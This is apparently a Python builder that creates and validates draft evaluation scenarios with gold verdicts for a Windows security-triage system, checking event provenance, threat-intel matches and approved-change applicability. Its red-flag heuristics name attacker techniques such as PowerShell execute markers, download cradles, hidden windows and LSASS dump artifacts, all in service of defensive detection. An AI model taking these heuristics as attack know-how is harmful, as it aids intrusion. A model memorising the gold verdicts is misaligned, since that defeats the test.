"""Builds the five E2 scenario DRAFTS, revision v8 (design revision 4.8), for independent review.

Revision v8 (design revision 4.8, 2026-12-22) differs from v7 in draft D4 ONLY: its gold triage priority is `medium` (v7: `high`)
and its `triage_path` / `what_would_change` narrative say so (§5.10 note and §13.8 of the design document; the CTX sub-label
`reference_data_not_current_for_observed_version` rests on the unverified Sysmon field FileVersion, blocker B-1, so it is not
verified evidence that reference data is not current). D1, D2, D3 and D5, every event, every scenario identifier (the `v7draftNN_`
prefixes are deliberately kept) and the taxonomy are unchanged (the build asserts this against the preserved v7 file). v7 and its
builder `build_drafts_v7.py` are kept byte-identical; this builder refuses to write any prior version.

Status: DEVELOPMENT / POLICY-VALIDATION CASES under the approved option A. They are NOT confirmatory held-out data: they were
written together with the policies, and the deterministic baseline D0 reproduces every expected verdict. v0-v7 (and
their builders) are kept unchanged; this builder verifies their hashes before doing anything.

    python -I evaluation/scenarios/drafts_for_review/build_drafts_v8.py             # build; refuses to overwrite a different file
    python -I evaluation/scenarios/drafts_for_review/build_drafts_v8.py --check     # rebuild in memory, verify the file is identical
    python -I evaluation/scenarios/drafts_for_review/build_drafts_v8.py --selftest  # negative + positive validator tests (temp dir only)
    python -I evaluation/scenarios/drafts_for_review/build_drafts_v8.py --audit-doc # read-only consistency audit of the design doc
    python -I evaluation/scenarios/drafts_for_review/build_drafts_v8.py --force     # overwrite v8 deliberately

What a passing build means - and does NOT mean:
  * it means every event validates against the unchanged aegis.security.schemas.NormalizedEvent with no silent field loss; record
    identities and raw-record hashes are unique; groups/context records partition the events; every reference resolves within the
    same scenario; labels and gold enums are valid; every context-record field carries a declared provenance (documented source,
    assumption, AEGIS-derived value or synthetic schema); no ConfigMgr field is claimed native unless Microsoft documents it; every
    hash field is AEGIS-derived and recomputes; no script identifier/hash is presented as a ConfigMgr field; a ConfigMgr script NAME
    is never used as an identity (duplicate names are permitted); and the deterministic facts each hand-written justification relies
    on are recomputed and asserted.
  * --audit-doc means only that the design document's decision table, consistency matrix and drafts agree with one another and with
    the stated invariants, and that no superseded policy version is referenced. It is a document consistency check.
  * it does NOT mean that PROV/CTX/AGG/COMP/TRIAGE/DL are implemented or tested. The helpers below are draft-validation fact
    checks; they compute no verdict. Gold verdicts are hand-derived and recorded with their derivation path.
"""
from __future__ import annotations

import argparse
import base64
import copy
import hashlib
import ipaddress
import json
import re
import sys
import tempfile
from datetime import datetime, timedelta
from pathlib import Path, PureWindowsPath

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))

from aegis.security.process_analysis import command_features, decode_encoded_command  # noqa: E402
from aegis.security.schemas import NormalizedEvent  # noqa: E402

HERE = Path(__file__).resolve().parent
OUT = HERE / "qwen_roles_drafts_v8.json"
DESIGN_DOC = ROOT / "docs" / "experiment_design_qwen_roles.md"
PRIOR = {"qwen_roles_drafts_v0.json": "234d9b8174b72a8c", "qwen_roles_drafts_v1.json": "f6d0e7d75b002935",
         "qwen_roles_drafts_v2.json": "b412fc297923c6e8", "qwen_roles_drafts_v3.json": "242676290d5398e7",
         "qwen_roles_drafts_v4.json": "5214692208a0bf98",
         "qwen_roles_drafts_v5.json": "2ee02ef0655ff0b2",
         "qwen_roles_drafts_v6.json": "3c27c11b69b96910",
         "qwen_roles_drafts_v7.json": "01d52c4279e7a2dc"}
POLICY_VERSIONS = {"provenance": "PROV-1.4", "context": "CTX-1.5", "aggregation": "AGG-2.4", "compromise": "COMP-1.5",
                   "triage": "TRIAGE-2.4", "deterministic_labeller": "DL-2.0", "status": "proposed; not implemented; not frozen"}
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CCM = r"C:\Windows\CCM\CcmExec.exe"
FIELDS = set(NormalizedEvent.model_fields)

TAXONOMY = {
    "malicious_indicative": ["brute_force_authentication", "credential_dumping", "obfuscated_command",
                             "command_interpreter_execution", "ingress_tool_transfer", "scheduled_task_persistence",
                             "local_account_creation", "account_privilege_change", "remote_service_lateral_movement",
                             "registry_run_key_persistence", "service_creation", "log_clearing_or_defense_impairment",
                             "signed_binary_proxy_execution", "wmi_execution", "malicious_document_execution",
                             "known_malicious_indicator"],
    "benign_indicative": ["trusted_signed_software", "sanctioned_admin_activity", "normal_user_activity"],
    "non_committal": ["unknown_behaviour", "insufficient_information"],
}
LABELS = {l for v in TAXONOMY.values() for l in v}
VERDICTS = {"malicious", "benign", "insufficient_evidence", "conflicting"}
COMPROMISE = {"none_observed", "attempted", "probable", "confirmed", "undetermined"}
TRIAGE = {"critical", "high", "medium", "low"}
CONTEXT_KINDS = {"change_record", "threat_intel_match", "telemetry_gap", "telemetry_inventory", "endpoint_reference",
                 "configmgr_script_approval", "configmgr_script_status", "agent_activity_log", "approved_script_content"}
CONFIGMGR_KINDS = {"configmgr_script_approval", "configmgr_script_status", "agent_activity_log"}
REQUIRED_SECTIONS = ("gold", "telemetry_groups", "context_records", "context_applicability", "expected_indicators",
                     "expected_red_flags", "activity_states", "aggregation_path", "compromise_path", "triage_path",
                     "evidence_for", "evidence_against", "telemetry_gaps", "what_would_change", "alternative_outcomes",
                     "label_sensitivity", "changes_from_v6", "events")
HASH_FIELD = re.compile(r"(sha256|sha1|md5|hash)", re.I)

# Native-field register for TELEMETRY records used by the drafts (decision 5: no field may be claimed verified without the installed
# schema or authoritative field documentation). Every metadata key of a draft telemetry event must be listed for its record type.
SYSTEM_FIELD = "windows_system_field: EventRecordID from the event's System element"
SEC_FIELD = "security_event_field: Microsoft-documented field name of this Security event; not re-checked in this session"
SYSMON_UNVERIFIED = ("sysmon_field_unverified: name assumed from the `sysmon -s` schema; NOT verified (no Sysmon installed here; the "
                     "Microsoft Sysmon page lists no fields)")
PROXY_SCHEMA = "synthetic_schema: AEGIS normalised proxy record (not a product format)"
SEC = "Microsoft-Windows-Security-Auditing"
TELEMETRY_FIELDS = {
    (SEC, 4625): {"EventRecordID": SYSTEM_FIELD, "LogonType": SEC_FIELD, "Status": SEC_FIELD, "SubStatus": SEC_FIELD,
                  "WorkstationName": SEC_FIELD, "AuthenticationPackageName": SEC_FIELD},
    (SEC, 4624): {"EventRecordID": SYSTEM_FIELD, "LogonType": SEC_FIELD, "TargetLogonId": SEC_FIELD, "WorkstationName": SEC_FIELD},
    (SEC, 4672): {"EventRecordID": SYSTEM_FIELD, "SubjectLogonId": SEC_FIELD, "PrivilegeList": SEC_FIELD},
    (SEC, 4688): {"EventRecordID": SYSTEM_FIELD, "SubjectLogonId": SEC_FIELD},
    ("Microsoft-Windows-Sysmon", 1): {"EventRecordID": SYSTEM_FIELD, "ProcessGuid": SYSMON_UNVERIFIED, "ParentProcessGuid": SYSMON_UNVERIFIED,
                                      "IntegrityLevel": SYSMON_UNVERIFIED, "FileVersion": SYSMON_UNVERIFIED},
    ("Microsoft-Windows-Sysmon", 3): {"EventRecordID": SYSTEM_FIELD, "ProcessGuid": SYSMON_UNVERIFIED,
                                      "dest_hostname": SYSMON_UNVERIFIED + "; reverse-DNS host name, never used for matching"},
    ("Microsoft-Windows-Sysmon", 11): {"EventRecordID": SYSTEM_FIELD, "ProcessGuid": SYSMON_UNVERIFIED, "TargetFilename": SYSMON_UNVERIFIED},
    ("WebProxy", None): {k: PROXY_SCHEMA for k in ("source_record_id", "proxy_mode", "method", "url", "status", "bytes_received",
                                                   "content_type")},
}
# Fields that must never appear on a record type (known non-native or AEGIS-derived facts presented as native).
FORBIDDEN_NATIVE = {("Microsoft-Windows-Sysmon", 1): {"Signed", "SignatureStatus", "Signature", "Publisher"},
                    (SEC, 4688): {"CommandLineTruncated"}}
SCRIPT_ID_FIELD = re.compile(r"(guid|script_?id|script_?hash|script_?version)", re.I)

# ---- field provenance for synthetic context records (D-12: never misrepresent a source) ---------------------------------
CM_SCRIPTS = "https://learn.microsoft.com/en-us/intune/configmgr/apps/deploy-use/create-deploy-scripts"
CM_LOGS = "https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files"
PROVENANCE_PREFIXES = ("documented:", "assumed:", "aegis_derived:", "synthetic_schema:")
# ConfigMgr fields that the two Microsoft pages above actually document (verified 2026-11-30). Anything else on a ConfigMgr
# record must be marked assumed / aegis_derived. ScriptGuid and ScriptHash are NOT documented for Scripts.log.
CONFIGMGR_DOCUMENTED = {
    "configmgr_script_approval": {"approval_state", "author", "approver", "script_name"},
    "configmgr_script_status": {"client_operation_id", "exit_code", "output_format"},
    "agent_activity_log": set(),
    # the cited page does not document that approvers can view or export the script text, so nothing here is "documented"
    "approved_script_content": set(),
}

NON_PUBLIC = [ipaddress.ip_network(n) for n in ("10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8",
                                                 "169.254.0.0/16", "::1/128", "fc00::/7", "fe80::/10")]
USER_WRITABLE = ("\\users\\public\\", "\\appdata\\", "\\temp\\", "\\programdata\\")
SCRIPT_OR_EXE = (".ps1", ".exe", ".dll", ".bat", ".cmd", ".vbs", ".js", ".hta", ".scr")
OFFICE = {"winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe", "mspub.exe"}
INTERPRETERS = {"powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe"}
EXECUTE_MARKERS = ("iex", "invoke-expression", "& '", '& "', "start-process", "-file ")


# ------------------------------------------------------------------------------------------------ basic helpers
def is_public(ip: str) -> bool:
    a = ipaddress.ip_address(ip)
    return not any(a in n for n in NON_PUBLIC)


def b64ps(s: str) -> str:
    return base64.b64encode(s.encode("utf-16-le")).decode()


def ts(s: str) -> datetime:
    return datetime.fromisoformat(s.replace("Z", "+00:00"))


def base(p) -> str:
    return PureWindowsPath(p or "").name.lower()


def sha(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8")).hexdigest()


def check_event(e: dict) -> dict:
    """Schema validation + silent-field-loss detection (extra keys, round-trip alteration, timezone)."""
    extra = set(e) - FIELDS
    assert not extra, f"{e.get('event_uid')}: keys outside NormalizedEvent would be dropped silently: {sorted(extra)}"
    m = NormalizedEvent.model_validate(e)
    back = m.model_dump(mode="json", exclude_unset=True)
    if "timestamp" in e:
        assert m.timestamp is not None and m.timestamp.tzinfo is not None, f"{e['event_uid']}: timestamp lacks a timezone (malformed)"
        assert m.timestamp == ts(e["timestamp"]), f"{e['event_uid']}: timestamp altered"
        back["timestamp"] = e["timestamp"]
    assert back == e, f"{e['event_uid']}: schema round trip altered the event: {back} != {e}"
    return e


def ev(ds: str, n: int, t: str, **kw) -> dict:
    return check_event({"event_uid": f"{ds}:{n}", "dataset": ds, "record_ref": f"{ds}.jsonl#{n}", "timestamp": t, **kw})


def by_uid(evs):
    return {e["event_uid"]: e for e in evs}


# ------------------------------------------------------------------------------------------------ PROV-1.4 identities
# Three separate identities: EVENT-RECORD identity (which log record), PROCESS identity (which process instance) and
# BEHAVIOUR-ORIGIN identity (provenance root). They are never substituted for one another.
def raw_record_hash(e: dict) -> str:
    """Canonical raw-record hash: every field except ingestion bookkeeping (event_uid, record_ref, dataset)."""
    core = {k: v for k, v in e.items() if k not in ("event_uid", "record_ref", "dataset")}
    return hashlib.sha256(json.dumps(core, sort_keys=True, ensure_ascii=False).encode("utf-8")).hexdigest()


def event_record_identity(e: dict):
    """Windows: (computer, channel, provider, EventRecordID) - EventRecordID alone is never an identity (counters are per
    channel per computer and restart after a log clear). Non-Windows records: (provider, source record id or record_ref)."""
    rid = (e.get("metadata") or {}).get("EventRecordID")
    if rid is not None:
        return ("win", (e.get("hostname") or "").lower(), e.get("channel"), e.get("provider"), rid)
    return ("src", e.get("provider"), (e.get("metadata") or {}).get("source_record_id") or e.get("record_ref"))


def duplicate_status(a: dict, b: dict) -> str:
    """distinct | duplicate (same identity + same raw hash, or same raw hash without a native identity) | collision."""
    same_id = event_record_identity(a) == event_record_identity(b) and event_record_identity(a)[0] == "win"
    same_raw = raw_record_hash(a) == raw_record_hash(b)
    if same_id and same_raw:
        return "duplicate"
    if same_id and not same_raw:
        return "collision"           # e.g. counter restart after a log clear: keep both, flag, never merge silently
    if same_raw and event_record_identity(a)[0] == "src":
        return "duplicate"           # re-ingestion of a record that has no native identity
    return "distinct"


def process_identity(e: dict, evs: list) -> str | None:
    """Sysmon ProcessGuid when present; else host+PID+start time+image of the latest preceding creation record of that PID with a
    matching image (PID-reuse guard); else an explicitly UNANCHORED identity. PID alone is never an identity."""
    if e.get("process_id") is None:
        return None
    g = (e.get("metadata") or {}).get("ProcessGuid")
    if g:
        return f"{e.get('hostname')}|guid:{g}"
    cands = [c for c in evs if c.get("category") == "process_creation" and c.get("hostname") == e.get("hostname")
             and c.get("process_id") == e.get("process_id") and ts(c["timestamp"]) <= ts(e["timestamp"])
             and base(c.get("process_name")) == base(e.get("process_name"))]
    if cands:
        c = max(cands, key=lambda x: (ts(x["timestamp"]), x["event_uid"]))
        return f"{c['hostname']}|pid:{c['process_id']}|start:{c['timestamp']}|{base(c.get('process_name'))}"
    return f"{e.get('hostname')}|pid:{e.get('process_id')}|UNANCHORED|{base(e.get('process_name'))}"


def same_process_start(a: dict, b: dict) -> bool:
    """Merge rule for a Security 4688 record and a Sysmon 1 record (PROV-1.4 §5.1): same computer; 4688 NewProcessId == Sysmon
    ProcessId; same image path (case-insensitive); 4688 creator ProcessId == Sysmon ParentProcessId; equal command lines when
    both carry one; |dt| <= 2 s. Ambiguity (more than one candidate) is handled by the caller: no merge."""
    pair = {a.get("event_id"), b.get("event_id")}
    if pair != {4688, 1}:
        return False
    return ((a.get("hostname") or "").lower() == (b.get("hostname") or "").lower()
            and a.get("process_id") == b.get("process_id")
            and (a.get("process_name") or "").lower() == (b.get("process_name") or "").lower()
            and a.get("parent_process_id") == b.get("parent_process_id")
            and (not a.get("command_line") or not b.get("command_line") or a["command_line"] == b["command_line"])
            and abs(ts(a["timestamp"]) - ts(b["timestamp"])) <= timedelta(seconds=2))


def creation_of(pi: str, evs: list):
    for c in evs:
        if c.get("category") == "process_creation" and process_identity(c, evs) == pi:
            return c
    return None


def entailed(e: dict, evs: list) -> bool:
    """A network/file record is a direct consequence of its process's command when the destination or path appears literally
    in the plain or decoded command of the same process instance."""
    c = creation_of(process_identity(e, evs), evs)
    if not c or not c.get("command_line"):
        return False
    text = (c["command_line"] + " " + (decode_encoded_command(c["command_line"]) or "")).lower()
    if e.get("dest_ip"):
        return e["dest_ip"].lower() in text
    tgt = str((e.get("metadata") or {}).get("TargetFilename", "")).lower()
    return bool(tgt) and tgt in text


def partial_decode_prefix(cmd: str) -> str:
    tok = cmd.split("-EncodedCommand", 1)[1].strip().split()[0]
    n = (len(tok) // 4) * 4
    raw = base64.b64decode(tok[:n])
    return raw[: len(raw) // 2 * 2].decode("utf-16-le")


# ------------------------------------------------------------------------------------------------ CTX-1.5 fact helpers
def runtime_content(proc: dict):
    """Runtime evidence of the content that actually executed: the decoded -EncodedCommand text of THIS process instance.
    (A PowerShell 4104 script-block record would be the documented alternative; none is used in the drafts.) None when the
    executed content is not visible in telemetry - e.g. a script launched from a file whose text is not logged."""
    return decode_encoded_command(proc.get("command_line") or "")


REQUIRED_DIMENSIONS = ("status", "host", "time", "mechanism", "principal", "action", "independent_telemetry")


def change_applicability(change: dict, proc: dict, approvals=(), statuses=(), contents=()) -> tuple[str, dict]:
    """Per-dimension applicability of a change record to a PROCESS behaviour instance (CTX-1.5).

    Required dimensions take match | mismatch | undeclared | not_observable | defective; an undeclared or not-observable required
    dimension is never a wildcard (-> PARTIAL). Exact action identity for script content is established ONLY by
        AEGIS-derived SHA-256 of the runtime-visible executed content  ==  AEGIS-derived SHA-256 of the approved content export
    where the export is reached through the change record's attachment reference (never through a script name). ConfigMgr approval
    and status records are CORROBORATING: they are linkable only by script name (duplicate names are permitted, and no script
    identifier or hash is documented), so they can contradict but can never supply exact identity."""
    m = change["metadata"]
    d = {"status": "match" if m.get("status") == "approved" else "mismatch",
         "host": "match" if proc.get("hostname") in (m.get("scope_hosts") or []) else "mismatch",
         "time": "match" if ts(m["window_start"]) <= ts(proc["timestamp"]) <= ts(m["window_end"]) else "mismatch"}
    imgs = m.get("mechanism_images")
    d["mechanism"] = "undeclared" if imgs is None else (
        "match" if base(proc.get("parent_process")) in imgs or base(proc.get("process_name")) in imgs else "mismatch")
    prn = m.get("scope_principals")
    d["principal"] = "undeclared" if prn is None else ("match" if proc.get("username") in prn else "mismatch")
    # R-7: the context record and the agreeing telemetry must come from different providers
    # (same provider = no independent agreement is observable -> PARTIAL, never FULL)
    d["independent_telemetry"] = "match" if proc.get("provider") and proc.get("provider") != change.get("provider") else "not_observable"
    acts = m.get("approved_actions")
    linked = None
    if acts is None:
        d["action"] = "undeclared"
    else:
        results = []
        for a in acts:
            if a.get("installer_image"):
                results.append(("match" if base(proc.get("process_name")) == a["installer_image"] else "mismatch", a))
                continue
            ref = a.get("approved_content_ref")
            exp = [c for c in contents if c["metadata"].get("attachment_id") == ref
                   and c["metadata"].get("attached_to_change") == m.get("change_id")] if ref else []
            if len(exp) != 1 or sha(exp[0]["metadata"]["script_text"]) != exp[0]["metadata"]["script_text_sha256_derived"] \
                    or exp[0]["metadata"]["script_text_sha256_derived"] != a.get("content_sha256_derived"):
                results.append(("defective", a))       # approved content missing, ambiguous or hash not reproducible
                continue
            executed = runtime_content(proc)
            if executed is None:
                results.append(("not_observable", a))  # the content that ran is not visible: no exact link is possible
                continue
            results.append(("match" if sha(executed) == a["content_sha256_derived"] else "mismatch", a))
        order = ("match", "defective", "not_observable", "mismatch")
        best = min(results, key=lambda r: order.index(r[0])) if results else ("mismatch", None)
        d["action"], linked = best
    if linked and linked.get("configmgr_script_name"):
        name = linked["configmgr_script_name"]
        ap = [a for a in approvals if a["metadata"].get("script_name") == name]
        d["product_approval_corroborating"] = (
            "not_observable" if not ap else
            "name_consistent_not_exact" if any(a["metadata"]["approval_state"] == "Approved"
                                               and a["metadata"]["approver"] != a["metadata"]["author"] for a in ap)
            else "mismatch")                           # no record of that name is Approved by a non-author
        d["same_name_approval_records"] = len(ap)
        st = [s for s in statuses if s["metadata"].get("device") == proc.get("hostname") and s["metadata"].get("script_name") == name
              and ts(m["window_start"]) <= ts(s["timestamp"]) <= ts(m["window_end"])]
        d["operation_record_corroborating"] = "not_observable" if not st else "recorded_name_only_not_linkable"
    req = [d[k] for k in REQUIRED_DIMENSIONS]
    if d["status"] == "mismatch":
        return "NOT_APPROVED", d
    if "mismatch" in (d["host"], d["time"], d["mechanism"]):
        return "UNRELATED", d
    if "defective" in req:
        return "DEFECTIVE", d
    if "mismatch" in req or d.get("product_approval_corroborating") == "mismatch":
        return "CONTRADICTED", d
    if "undeclared" in req or "not_observable" in req:
        return "PARTIAL", d
    return "FULL", d


def endpoint_list_applicability(ref: dict, net: dict, proc: dict, max_age_days: int = 90, signature: dict | None = None) -> tuple[str, dict]:
    """D-5: a vendor list applies only if authentic (official vendor source with recorded retrieval + document hash), current
    (covers the observed version AND published <= max_age_days before the event), and applicable (publisher, process); then the
    destination must be listed exactly. CTX-1.5: the publisher must come from an ADMISSIBLE code-signature record (`signature`:
    {"status": "Valid", "publisher": ...}); none is verified in this experiment, so without one the dimension is not_observable and
    the list does not apply (fail closed). Signature fields are never read from a Sysmon 1 record."""
    m, pm = ref["metadata"], proc.get("metadata") or {}
    ver = ".".join(str(pm.get("FileVersion", "")).split(".")[:2])
    age = (ts(net["timestamp"]) - ts(m["list_version"] + "T00:00:00Z")).days
    d = {"authentic": "match" if m.get("source") == "vendor_official" and m.get("retrieved_at") and m.get("document_sha256") else "mismatch",
         "publisher": ("not_observable" if not signature else
                       "match" if m.get("publisher") == signature.get("publisher") and signature.get("status") == "Valid" else "mismatch"),
         "process": "match" if m.get("process") == base(net.get("process_name")) else "mismatch",
         "version_current": "match" if ver in (m.get("covers_versions") or []) and 0 <= age <= max_age_days else "mismatch"}
    if "mismatch" in d.values() or "not_observable" in d.values():
        return "NOT_COVERING", d
    d["destination_exact"] = "match" if net.get("dest_ip") in m.get("endpoints", []) else "mismatch"
    return ("FULL" if d["destination_exact"] == "match" else "CONTRADICTED"), d


VETTED = {"vetted_commercial", "isac", "internal"}


EXTERNAL_BASES = {"external_sightings", "external_report"}
SYSMON = "Microsoft-Windows-Sysmon"
HEX64 = re.compile(r"^[0-9A-Fa-f]{64}$")
SCRIPT_EXT = (".ps1", ".psm1", ".bat", ".cmd", ".vbs", ".js", ".hta", ".txt")
# EDR file records are admissible only with every field below, each mapped to the product's field documentation (field_doc_ref).
EDR_REQUIRED = ("edr_product", "field_doc_ref", "hash_algorithm", "hash", "target_path", "event_time", "process_guid")
TI_TYPES = ("ipv4", "sha256")      # rev 4.4: domain indicators are out of scope (no exact domain-matching rule is implemented)


def ti_evidence_independent(ti: dict, observed: dict) -> bool:
    """Evidence provenance (AGG-2.4 I-2e, CTX-1.5 first-seen provenance). Required, else fail closed:
      finding_basis in EXTERNAL_BASES (not derived from the evaluated telemetry);
      first_seen_kind == "original_observation": first_seen is the ORIGINAL source's first observation - not feed ingestion,
        AEGIS import, aggregator republication or another feed's copy;
      first_seen_ref: a reference to that original source record (report id / submission id);
      first_seen strictly before the evaluated record."""
    m = ti.get("metadata") or {}
    try:
        return (m["finding_basis"] in EXTERNAL_BASES and m["first_seen_kind"] == "original_observation"
                and bool(str(m["first_seen_ref"]).strip())
                and ts(m["first_seen"] + "T00:00:00Z") < ts(observed["timestamp"]))
    except (KeyError, TypeError, ValueError):
        return False


def parse_sysmon_sha256(value) -> str | None:
    """Sysmon hash fields hold 'ALG=hex' entries (algorithms depend on the HashAlgorithms configuration). Only an explicit SHA256
    entry with 64 hex digits is accepted; anything else fails closed."""
    if not isinstance(value, str):
        return None
    for part in value.split(","):
        k, _, v = part.partition("=")
        if k.strip().upper() == "SHA256" and HEX64.match(v.strip()):
            return v.strip().lower()
    return None


def content_hash_record(rec: dict) -> dict | None:
    """PROV-1.4 source semantics: is `rec` an admissible CONTENT-HASH record? Returns {path, sha256, guid, time, source} or None.
      Sysmon 15 FileCreateStreamHash - logged when a NAMED stream is created (e.g. a browser's Zone.Identifier mark of the web);
        it hashes the unnamed stream (the file contents). Admissible for that file only.
      Sysmon 29 FileExecutableDetected - creation of a new executable (PE) file. Never admissible for a script/text path.
      EDR file record - admissible only with every EDR_REQUIRED field and hash_algorithm SHA256.
    Sysmon 11 FileCreate carries no hash or size and is never a hash record. Field names follow the `sysmon -s` schema."""
    md = rec.get("metadata") or {}
    if rec.get("provider") == SYSMON and rec.get("event_id") in (15, 29):
        path = str(md.get("TargetFilename") or "")
        h = parse_sysmon_sha256(md.get("Hash") if rec["event_id"] == 15 else md.get("Hashes"))
        if rec["event_id"] == 29 and path.lower().endswith(SCRIPT_EXT):
            return None
        if not (path and h and md.get("ProcessGuid")):
            return None
        return {"path": path.lower(), "sha256": h, "guid": md["ProcessGuid"], "time": rec["timestamp"], "source": f"sysmon{rec['event_id']}"}
    if rec.get("category") == "edr_file":
        if not all(md.get(k) not in (None, "") for k in EDR_REQUIRED):
            return None
        if str(md["hash_algorithm"]).upper() != "SHA256" or not HEX64.match(str(md["hash"])):
            return None
        try:
            ts(md["event_time"])
        except (TypeError, ValueError):
            return None
        return {"path": str(md["target_path"]).lower(), "sha256": str(md["hash"]).lower(), "guid": md["process_guid"],
                "time": md["event_time"], "source": "edr"}
    return None


def payload_hash_tied(hash_rec: dict, evs: list) -> tuple[bool, str]:
    """I-2f, non-circular: a content hash belongs to the transferred content only if ALL hold -
      (1) hash_rec is an admissible content-hash record (content_hash_record);
      (2) it is attributed (ProcessGuid / EDR process_guid) to exactly one process-creation record on the same host;
      (3) that process's plain/decoded command contains a download indicator AND names the hashed path (entailment);
      (4) transfer is confirmed by a DIFFERENT record: a proxy/HTTP 2xx record with bytes > 0 merged into that process's flow;
          the hash record itself can never confirm transfer (activity_states only reads proxy records);
      (5) the hash record is not earlier than the transfer confirmation.
    Any failure -> (False, reason)."""
    h = content_hash_record(hash_rec)
    if h is None:
        return False, "inadmissible hash record (event semantics, fields or algorithm)"
    procs = [e for e in evs if e.get("category") == "process_creation" and (e.get("metadata") or {}).get("ProcessGuid") == h["guid"]
             and (e.get("hostname") or "").lower() == (hash_rec.get("hostname") or "").lower()]
    if len(procs) != 1:
        return False, "no unique supported process attribution"
    proc = procs[0]
    f = command_features(proc.get("command_line"))
    text = ((proc.get("command_line") or "") + " " + (f.decoded_text or "")).lower()
    if not f.download_cradle:
        return False, "attributed process has no download command"
    if h["path"] not in text:
        return False, "hashed path is not the path named by the downloading command"
    st = activity_states(proc, evs)
    if hash_rec["event_uid"] in st["transfer_evidence_uids"]:
        return False, "circular: the hash record is the transfer evidence"
    tr = [e for e in evs if e["event_uid"] in st["transfer_evidence_uids"]]
    if not st["transfer_confirmed"] or not tr:
        return False, "no independent transfer confirmation"
    if ts(h["time"]) < max(ts(e["timestamp"]) for e in tr):
        return False, "hash record precedes the transfer confirmation"
    return True, "tied"


def validated_dump_artifact(rec: dict, s1_guid: str, s1_time: str) -> bool:
    """COMP-1.5: a VALIDATED LSASS dump artifact (the only S1 evidence that yields 'probable'). Required, else False:
    an EDR file record with every EDR_REQUIRED field plus file_size, file_type and file_type_basis; attributed to the S1 process
    instance; file_size > 0; file_type 'windows_minidump' established from the CONTENT signature ('MDMP' header), never from the
    file name or extension; SHA-256 hash; recorded at or after the S1 access/command. A '.dmp' name, a Sysmon 11 FileCreate
    record, or a size without a content-signature check never qualifies."""
    md = rec.get("metadata") or {}
    if rec.get("category") != "edr_file":
        return False
    need = EDR_REQUIRED + ("file_size", "file_type", "file_type_basis")
    if not all(md.get(k) not in (None, "") for k in need):
        return False
    try:
        return (md["process_guid"] == s1_guid and int(md["file_size"]) > 0 and md["file_type"] == "windows_minidump"
                and md["file_type_basis"] == "content_signature_MDMP" and str(md["hash_algorithm"]).upper() == "SHA256"
                and bool(HEX64.match(str(md["hash"]))) and ts(md["event_time"]) >= ts(s1_time))
    except (TypeError, ValueError):
        return False


def ti_tier(ti: dict, observed: dict, evs: list | None = None) -> tuple[str, float, str | None]:
    """TI tier (high|medium|low) and, for medium, its grade (R-4):
      corroboration_grade - vetted source AND shared_infrastructure explicitly False: may contribute to M / corroborate an SP;
      unverified          - community/unverified source, or sharing unknown: blocks benign and raises triage, never contributes to M.
    Supported indicator types (rev 4.4): ipv4 - exact equality of canonical IPv4 addresses, matched on an observed connection or
    proxy record of this scenario (matched_event = that record); sha256 - 64 hex digits, matched on an admissible content-hash
    record tied to the transferred content (payload_hash_tied). Any other type (domain, ipv6, url, ...) -> low. No inference
    (domain->IP, CIDR, parent domain) is ever a match. A finding that is not evidence-independent -> low. Defects -> low."""
    m = ti.get("metadata") or {}
    try:
        itype = m["indicator_type"]
        if itype not in TI_TYPES:
            return "low", float("nan"), None
        if itype == "sha256":
            h = content_hash_record(observed)
            exact = (m["match_type"] == "exact" and HEX64.match(str(m["indicator"])) is not None and h is not None
                     and h["sha256"] == str(m["indicator"]).lower())
            relevant = (m["matched_on"] == "observed_file_hash" and m["matched_event"] == observed["event_uid"]
                        and evs is not None and payload_hash_tied(observed, evs)[0])
        else:
            exact = (m["match_type"] == "exact" and observed.get("category") in {"network_connection", "proxy_http"}
                     and ipaddress.IPv4Address(str(m["indicator"])) == ipaddress.IPv4Address(str(observed["dest_ip"])))
            relevant = m["matched_on"] == "observed_connection" and m["matched_event"] == observed["event_uid"]
        age = max(0.0, (ts(observed["timestamp"]) - ts(m["last_seen"] + "T00:00:00Z")).total_seconds() / 86400)
        conf, rel, shared = m["confidence"], m["source_reliability"], m["shared_infrastructure"]
    except (KeyError, TypeError, ValueError, ipaddress.AddressValueError):
        return "low", float("nan"), None
    if not ti_evidence_independent(ti, observed):
        return "low", round(age, 2), None
    if exact and relevant and age <= 30 and conf == "high" and rel in VETTED and shared is False:
        return "high", round(age, 2), None
    if exact and relevant and age <= 90 and conf in {"medium", "high"} and shared is not True:
        grade = "corroboration_grade" if rel in VETTED and shared is False else "unverified"
        return "medium", round(age, 2), grade
    return "low", round(age, 2), None


def red_flags(evs: list, applicable_lists=()) -> dict:
    """RF1-RF7 per event uid with provenance roots. ExecutionPolicy Bypass / -NoProfile / -NonInteractive are never red flags.
    RF6 uses only APPLICABLE allow-lists (a stale or non-covering list yields no RF6)."""
    out = {}
    for e in evs:
        rf = []
        pi = process_identity(e, evs)
        proot = f"PI:{pi}" if pi else None
        f = command_features(e.get("command_line")) if e.get("command_line") else None
        if f and f.download_cradle:
            rf.append(("RF1_download_cradle", proot))
        if f and f.hidden_window:
            rf.append(("RF2_hidden_window", proot))
        if e.get("category") == "process_creation" and base(e.get("parent_process")) in OFFICE and base(e.get("process_name")) in INTERPRETERS:
            rf.append(("RF3_office_parent_of_interpreter", proot))
        if e.get("category") == "network_connection" and e.get("dest_ip") and is_public(e["dest_ip"]) and pi:
            c = creation_of(pi, evs)
            cf = command_features(c["command_line"]) if c and c.get("command_line") else None
            if cf and (cf.encoded_command or cf.download_cradle):
                rf.append(("RF4_public_destination_of_encoded_or_cradle_process", proot))
        tgt = str((e.get("metadata") or {}).get("TargetFilename", "")).lower()
        if e.get("category") == "file_creation" and tgt.endswith(SCRIPT_OR_EXE) and any(u in tgt for u in USER_WRITABLE):
            rf.append(("RF5_script_or_executable_in_user_writable_path", proot if entailed(e, evs) else f"BI:{e['event_uid']}"))
        if e.get("category") == "network_connection" and e.get("dest_ip"):
            for ref, verdict in applicable_lists:
                if verdict == "CONTRADICTED" and ref["metadata"]["process"] == base(e.get("process_name")):
                    rf.append(("RF6_destination_outside_applicable_allow_list", f"OBS:{e['dest_ip']}"))
        if rf:
            out[e["event_uid"]] = rf
    return out


def rf_view(rfs: dict) -> dict:
    return {u: [r for r, _ in v] for u, v in rfs.items()}


